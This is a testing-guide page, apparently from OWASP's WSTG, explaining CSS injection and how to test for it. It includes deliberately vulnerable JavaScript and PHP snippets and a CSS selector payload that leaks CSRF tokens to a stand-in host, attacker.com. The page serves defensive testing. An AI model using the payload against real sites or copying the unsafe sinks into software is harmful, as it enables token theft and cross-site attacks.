# CSS Injection

|ID          |
|------------|
|WSTG-CLNT-05|

## Summary

A CSS Injection vulnerability involves the ability to inject arbitrary CSS code in the context of a trusted site which is rendered inside a victim's browser. The impact of this type of vulnerability varies based on the supplied CSS payload. It may lead to cross-site scripting or data exfiltration.

This vulnerability occurs when the application allows user-supplied CSS to interfere with the application's legitimate style sheets. Injecting code in the CSS context may provide an attacker with the ability to execute JavaScript in certain conditions, or to extract sensitive values using CSS selectors and functions able to generate HTTP requests. Generally, allowing users the ability to customize pages by supplying custom CSS files is a considerable risk.

The following JavaScript code shows a possible vulnerable script in which the attacker is able to control the `location.hash` (source) which reaches the `cssText` function (sink). This particular case may lead to DOM-based XSS in older browser versions; for more information, see the [DOM-based XSS Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/DOM_based_XSS_Prevention_Cheat_Sheet.html).

```html
<a id="a1">Click me</a>
<script>
    if (location.hash.slice(1)) {
    document.getElementById("a1").style.cssText = "color: " + location.hash.slice(1);
    }
</script>
```

> Note: Some CSS-based JavaScript execution techniques rely on legacy browser behavior (e.g., older versions of IE and Opera). While modern browsers mitigate most of these vectors, CSS injection can still enable data exfiltration, UI manipulation, and attack chaining.

The same vulnerability may appear in the case of reflected XSS, for example, in the following PHP code:

```html
<style>
p {
    color: <?php echo $_GET['color']; ?>;
    text-align: center;
}
</style>
```

Further attack scenarios involve the ability to extract data through the adoption of pure CSS rules. Such attacks can be conducted through CSS selectors, leading to the exfiltration of data, for example, CSRF tokens.

Here is an example of code that attempts to select an input with a `name` matching `csrf_token` and a `value` beginning with an `a`. By utilizing a brute-force attack to determine the attribute's `value`, it is possible to carry out an attack that sends the value to the attacker's domain, such as by attempting to set a background image on the selected input element.

```html
<style>
input[name=csrf_token][value^=a] {
    background-image: url(https://attacker.com/log?a);
}
</style>
```

Browsers do not load a background image for an `<input type="hidden">`, which is how CSRF tokens are usually sent. For those, apply the style to an element that is displayed, such as the form that contains the token: `form:has(input[name=csrf_token][value^=a])`.

Other attacks using solicited content such as CSS are highlighted in [Mario Heiderich's talk, "Got Your Nose"](https://www.youtube.com/watch?v=FIQvAaZj_HA) on YouTube.

## Test Objectives

- Identify CSS injection points.
- Assess the impact of the injection.

## How to Test

Code should be analyzed to determine if a user is permitted to inject content in the CSS context. Particularly, the way in which the site returns CSS rules on the basis of the inputs should be inspected.

The following is a basic example:

```html
<a id="a1">Click me</a>
<b>Hi</b>
<script>
    document.querySelector("a").addEventListener("click", function() {
        document.querySelector("b").setAttribute("style", "color: " + location.hash.slice(1));
    });
</script>
```

The above code contains a source `location.hash`, controlled by the attacker, that can inject directly in the `style` attribute of an HTML element. As mentioned above, this may lead to different results depending on the browser in use and the supplied payload.

The following pages provide examples of CSS injection vulnerabilities:

- [Password "cracker" via CSS and HTML5](https://html5sec.org/invalid/?length=25)
- [JavaScript based attacks using `CSSStyleDeclaration` with unescaped input](https://github.com/wisec/domxsswiki/wiki/CSS-Text-sink)
